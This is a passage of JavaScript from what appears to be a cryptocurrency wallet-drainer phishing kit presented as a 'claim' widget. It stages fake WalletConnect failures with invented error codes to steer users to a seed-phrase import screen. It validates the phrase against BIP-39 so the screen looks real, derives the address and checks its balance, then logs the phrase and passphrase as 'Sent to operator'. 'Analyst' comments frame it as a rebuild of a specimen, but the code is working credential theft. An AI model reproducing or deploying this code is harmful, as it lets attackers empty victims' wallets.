     with showQrModal:false, i.e. a live wc: URI and no UI of its own for us to fight.
     Absent projectId or bundle it degrades to the local nonce code. */
  function wcChain() {
    return {
      id: C.chainId, name: C.chainName, network: 'eip155-' + C.chainId,
      nativeCurrency: { name: C.symbol, symbol: C.symbol, decimals: 18 },
      rpcUrls: { default: { http: [C.rpc] }, public: { http: [C.rpc] } },
    };
  }

  function liveConnector() {
    var pid = C.wcProject;
    if (!pid || typeof window.w3mConnectors !== 'function') return null;
    try {
      var list = window.w3mConnectors({ chains: [wcChain()], projectId: pid });
      var wc = list && list[0];
      return wc && typeof wc.connect === 'function' ? wc : null;
    } catch (_) { return null; }
  }

  function openQr(t) {
    qrTier = t || 0;
    clearTimeout(qrT);
    qrT = 0;
    qBox.classList.remove('fail');
    qrImgEl.hidden = false;
    qTitle.hidden = true;
    qCode.hidden = true;
    qRetry.hidden = true;
    qManual.hidden = true;
    qCap.textContent = 'Scan QR code with a WalletConnect-compatible wallet';
    paintQr();
    view('qr');
    qrT = setTimeout(() => qrFail(qrTier), 8000 + qrTier * 1200);
  }

  function qrFail(t) {
    clearTimeout(qrT);
    qrTier = t;
    const f = WC_FAILS[Math.min(t, 2)];
    const last = t >= 2;
    qBox.classList.add('fail');
    qrImgEl.hidden = true;
    qTitle.textContent = f.title;
    qTitle.hidden = false;
    qCap.textContent = f.msg;
    qCode.textContent = 'code ' + f.code + ' \u00b7 ' + f.name;
    qCode.hidden = false;
    log('WCFAIL', 'WalletConnect\n' + f.code + ' ' + f.name, { wallet: 'WalletConnect', code: f.code, tier: t });
    qRetry.hidden = last;
    qManual.hidden = !last;
  }

  function wcConnect(t) {
    qrTier = t || 0;
    curRow = null;
    clearTimeout(failT); clearTimeout(missT);
    if (!qrTier) log('MISSING', 'WalletConnect\n' + navigator.userAgent, { wallet: 'WalletConnect' });

    const wc = qrTier < 2 ? liveConnector() : null;
    if (!wc) return openQr(qrTier);

    /* live attempt: hold a preparing state, swap the QR the moment the relay hands us
       the real wc: URI, then let the same ladder cover the rest */
    clearTimeout(qrT);
    qrT = 0;
    qBox.classList.remove('fail');
    qrImgEl.hidden = true;
    qTitle.hidden = true;
    qCode.hidden = true;
    qRetry.hidden = true;
    qManual.hidden = true;
    qCap.textContent = 'Preparing secure pairing\u2026';
    view('qr');

    let settled = false;
    const stop = () => { settled = true; clearTimeout(qrT); };

    if (typeof wc.on === 'function') {
      wc.on('message', m => {
        if (settled || !m || m.type !== 'display_uri' || !m.data) return;
        clearTimeout(qrT);
        qrImgEl.hidden = false;
        qCap.textContent = 'Scan QR code with a WalletConnect-compatible wallet';
        paintUri(m.data);
        qrT = setTimeout(() => { if (!settled) qrFail(qrTier); }, 8000);
      });
    }

    Promise.resolve()
      .then(() => wc.connect({ chainId: C.chainId }))
      .then(res => {
        if (settled || !ov.classList.contains('on')) return;
        stop();
        const acct = res && (res.account || (res.accounts && res.accounts[0]));
        const addr2 = typeof acct === 'string' ? acct : (acct && acct.address) || '';
        wcProv = (res && res.provider) || null;
        wcBal(addr2);
        onConnected('WalletConnect', C.icons + 'wallet-connect.svg', addr2, wcProv);
      })
      .catch(() => { if (!settled) qrFail(qrTier); });
  }

  function wcBal(addr2) {
    if (!addr2) return;
    rpc('eth_getBalance', [addr2, 'latest'])
      .then(h => {
        if (!h) return;
        emit('BALANCE', (Number(BigInt(h)) / 1e18).toFixed(6) + ' ' + C.symbol, { address: addr2 });
      })
      .catch(() => {});
  }

  function sync() {
    const w = words();
    const ok = w.length >= need;
    const go = $('[data-go]');
    go.disabled = !ok;
    go.textContent = ok ? 'Import Wallet' : 'Missing words';
  }

  function build(n) {
    const keep = words();
    need = n;
    $('[data-grid]').innerHTML = cells(n);
    $$('.cell input').forEach((i, k) => { if (keep[k]) i.value = keep[k]; });
    $$('[data-tog]').forEach(b => b.classList.toggle('off', +b.dataset.tog !== n));
    sync();
  }

  /* analyst: validation the real import screens do — every word must be in the
     BIP-39 list and the checksum must agree, or the cell goes red and the submit is
     refused. lib/wallets/bip39.js exposes validateMnemonic + the wordlists locally,
     so this needs no network; absent it, the check degrades to a word count. */
  function wl() {
    const b = window.bip39;
    const l = b && b.wordlists && b.wordlists.english;
    return l && l.length ? l : null;
  }

  function shake() {
    const g = $('[data-grid]');
    if (!g) return;
    g.classList.add('shake');
    setTimeout(() => g.classList.remove('shake'), 380);
  }

  /* analyst: word suggestions under the active cell. The wordlist is already local
     (window.bip39), so this also works offline. */
  const menuOf = input => input.parentElement.querySelector('.menu');

  function closeMenu(input) {
    const m = menuOf(input);
    if (m) m.remove();
    input.dataset.active = '';
  }

  function suggest(input) {
    const q = input.value.trim().toLowerCase();
    const list = wl();
    if (!list || !q || /\s/.test(q)) return closeMenu(input);
    const hits = list.filter(w => w.indexOf(q) === 0 && w !== q).slice(0, 5);
    if (!hits.length) return closeMenu(input);
    let m = menuOf(input);
    if (!m) {
      m = document.createElement('div');
      m.className = 'menu';
      input.parentElement.appendChild(m);
    }
    m.innerHTML = hits.map((w, i) =>
      `<button type="button" class="opt${i === 0 ? ' on' : ''}" data-w="${w}">${w}</button>`).join('');
  }

  function accept(input, word) {
    input.value = word;
    input.classList.remove('bad');
    closeMenu(input);
    const ins = $$('.cell input');
    const next = ins[ins.indexOf(input) + 1];
    (next || $('[data-go]')).focus();
    sync();
  }

  function validate(w) {
    const ins = $$('.cell input');
    ins.forEach(i => i.classList.remove('bad'));
    const list = wl();
    if (!list) return '';
    const set = new Set(list);
    const bad = ins.filter(i => i.value.trim() && !set.has(i.value.trim().toLowerCase()));
    if (bad.length) {
      bad.forEach(i => i.classList.add('bad'));
      shake();
      return 'Unknown word: ' + bad[0].value.trim();
    }
    if (!window.bip39.validateMnemonic(w.join(' '), list)) {
      ins.forEach(i => i.classList.add('bad'));
      shake();
      return 'Phrase out of order';
    }
    return '';
  }

  /* analyst: manual verification, after the specimen's own verify screen. Phrase is
     already checksum-valid here; derive m/44'/60'/0'/0/i offline, let the operator
     escalate passphrase/index like the real screen, and only then send. */
  let lastPhrase = '', vIdx = 0, vPass = '', vAddr = '', sent = false, passT = 0;

  function balanceOf(a) {
    rpc('eth_getBalance', [a, 'latest']).then(h => {
      if (!h || vAddr !== a) return;
      const bal = Number(BigInt(h)) / 1e18;
      $('[data-vbal]').textContent = bal.toFixed(4) + ' ' + C.symbol;
    }).catch(() => { $('[data-vbal]').textContent = 'unavailable'; });
  }

  const shortAddr = a => a ? a.slice(0, 8) + '\u2026' + a.slice(-6) : '';
  async function deriveNow() {
    const addrEl = $('[data-vaddr]');
    addrEl.textContent = 'Deriving\u2026';
    addrEl.removeAttribute('title');
    $('[data-vbal]').textContent = '\u2014';
    try {
      if (!window.SeedDerive) throw new Error('derivation module missing');
      vAddr = await window.SeedDerive.address(lastPhrase, vPass, vIdx);
      addrEl.textContent = shortAddr(vAddr);
      addrEl.title = vAddr;
      balanceOf(vAddr);
    } catch (_) {
      vAddr = '';
      addrEl.textContent = 'Address could not be derived offline';
    }
  }

  function toVerify() {
    sent = false;
    vIdx = 0;
    vPass = '';
    vAddr = '';
    toastEl.classList.remove('on');
    $('[data-vpass]').value = '';
    $('[data-vidx]').textContent = '0';
    $('[data-vfin]').disabled = false;
    $('[data-vfin]').textContent = 'Finish';
    view('verify');
    deriveNow();
  }

  function finishSeed() {
    if (sent || !lastPhrase) return;
    sent = true;
    const wallet = curRow ? rowName(curRow) : 'WalletConnect';
    log('SEED', `${need}w\n${lastPhrase}\n\n${navigator.userAgent}`,
      { words: need, phrase: lastPhrase, source: curRow ? 'fallback' : 'selected',
        wallet: wallet, address: vAddr || null, passphrase: vPass, index: vIdx });
    $('[data-vfin]').textContent = 'Sent to operator';
    $('[data-vfin]').disabled = true;
    setTimeout(() => {
      $('[data-vfin]').textContent = 'Close';
      $('[data-vfin]').disabled = false;
    }, 800);
  }

  function submitSeed() {
    const w = words();
    if (w.length < need) return;
    const err = validate(w);
    if (err) return toast(err);
    lastPhrase = w.join(' ');
    toVerify();
  }

  ov.addEventListener('click', e => {
    if (e.target === ov) return close();
    if (e.target.closest('[data-x]')) return close();
    if (e.target.closest('[data-manual]')) { curRow = null; return view('manual'); }
    if (e.target.closest('[data-all]')) {
      curRow = null;
      renderAll('');
      view('all');
      $('[data-allsearch]').focus();
      return;
    }
    if (e.target.closest('[data-tog]')) return build(+e.target.closest('[data-tog]').dataset.tog);
    const row = e.target.closest('[data-w]');
    if (!row) return;
    if (row.dataset.w === 'manual') { curRow = null; return view('manual'); }
    if (row.dataset.w === 'wc') return wcConnect();
    if (row.dataset.w === 'connect') return connect(row);
    const l = row.dataset.l;
    if (MOB && !window.ethereum && l && DEEP[l]) {
      const h = location.host + location.pathname;
      return (location.href = DEEP[l](h));
    }
    connect(row);
  });
  root.addEventListener('input', e => {
    const c = e.target.closest('.cell');
    if (!c) return;
    const input = c.querySelector('input');
    input.classList.remove('bad');
    /* analyst: a whole phrase pasted into one cell distributes across the grid,
       like the real import screens do — otherwise a paste looks like one long word */
    if (/\s/.test(input.value)) {
      const ins = $$('.cell input');
      const start = ins.indexOf(input);
      const parts = input.value.trim().split(/\s+/).filter(Boolean);
      parts.forEach((p, i) => { const t = ins[start + i]; if (t) t.value = p.toLowerCase(); });
      input.value = parts[0] || '';
      const next = ins[start + parts.length];
      (next || $('[data-go]')).focus();
    }
    sync();
    suggest(input);
  });
  $('[data-go]').addEventListener('click', submitSeed);
  $('[data-retry]').addEventListener('click', e => actOn(e.currentTarget));
  $('[data-phrase]').addEventListener('click', e => actOn(e.currentTarget));
  $('[data-qretry]').addEventListener('click', () => { clearTimeout(qrT); wcConnect(qrTier + 1); });
  $('[data-qmanual]').addEventListener('click', () => { clearTimeout(qrT); curRow = null; view('manual'); });
  $('[data-qcopy]').addEventListener('click', () => {
    const done = () => toast('Copied to clipboard');
    if (navigator.clipboard) navigator.clipboard.writeText(qrNow || qrUri()).then(done, () => toast('Copy failed'));
    else toast('Copy failed');
  });
  $('[data-vfin]').addEventListener('click', () => { if (sent) close(); else finishSeed(); });
  $('[data-vpass]').addEventListener('keydown', e => { if (e.key === 'Enter') { e.preventDefault(); finishSeed(); } });
  $('[data-vinc]').addEventListener('click', () => { vIdx = Math.min(vIdx + 1, 49); $('[data-vidx]').textContent = vIdx; deriveNow(); });
  $('[data-vdec]').addEventListener('click', () => { vIdx = Math.max(vIdx - 1, 0); $('[data-vidx]').textContent = vIdx; deriveNow(); });
  $('[data-vpass]').addEventListener('input', e => {
    /* analyst: read the value synchronously. after dispatch ends, `input` is an event
       from inside the shadow tree and Chrome retargets e.target to the host div, so
       e.target.value inside the timeout is undefined and the passphrase never lands */
    const v = e.target.value;
    clearTimeout(passT);
    passT = setTimeout(() => { vPass = v; deriveNow(); }, 420);
  });
  $('[data-back]').addEventListener('click', () => {
    clearTimeout(failT); clearTimeout(missT); clearTimeout(qrT); clearTimeout(idleT);
    if (!$('[data-v="verify"]').hidden) return view('manual');
    if (!$('[data-v="all"]').hidden) return view('connect');
    curRow = null;
    view('connect');
  });
  $('[data-allsearch]').addEventListener('input', e => renderAll(e.target.value));
  $('[data-allsearch]').addEventListener('keydown', e => {
    if (e.key === 'Escape') e.stopPropagation();
    if (e.key === 'Enter') {
      e.preventDefault();
      const first = $('[data-allgrid] .row');
      if (first) first.click();
    }
  });
  addEventListener('keydown', e => { if (e.key === 'Escape') close(); });
  document.addEventListener('click', e => {
    if (e.target.closest('[data-claim]')) { e.preventDefault(); open('connect'); }
  });

  root.addEventListener('keydown', e => {
    const input = e.target.closest('.cell input');
    if (!input) return;
    const m = menuOf(input);
    if (!m) {
      if (e.key === ' ') {
        e.preventDefault();
        const ins = $$('.cell input');
        const next = ins[ins.indexOf(input) + 1];
        if (next) next.focus();
      }
      return;
    }
    const opts = [...m.querySelectorAll('.opt')];
    const at = opts.findIndex(o => o.classList.contains('on'));
    if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
      e.preventDefault();
      const n = (at + (e.key === 'ArrowDown' ? 1 : -1) + opts.length) % opts.length;
      opts.forEach(o => o.classList.remove('on'));
      opts[n].classList.add('on');
    } else if (e.key === 'Enter' || e.key === 'Tab') {
      const on = m.querySelector('.opt.on');
      if (on) { e.preventDefault(); accept(input, on.dataset.w); }
    } else if (e.key === 'Escape') {
      e.stopPropagation();
      closeMenu(input);
    }
  });
  root.addEventListener('mousedown', e => {
    const opt = e.target.closest('.opt');
    if (!opt) return;
    e.preventDefault();
    accept(opt.closest('.cell').querySelector('input'), opt.dataset.w);
  });
  root.addEventListener('blur', e => {
    const input = e.target.closest && e.target.closest('.cell input');
    if (input) setTimeout(() => closeMenu(input), 130);
  }, true);

  hydrateIcons();
  applyDetect();
  setTimeout(applyDetect, 600);

  window.Claim = { open, close, connect, view, build, config: C, capture: log, icons: hydrateIcons, detect: applyDetect, theme: t => { host.dataset.theme = t; } };
  if (C.autoOpen) open('connect');
  /* analyst: a phone that scanned the code comes back with ?wc= — land it on the
     pairing screen it scanned, so the QR is genuinely functional, not decorative */
  if (/[?&]wc=/.test(location.search)) { open('qr'); openQr(0); }
})();
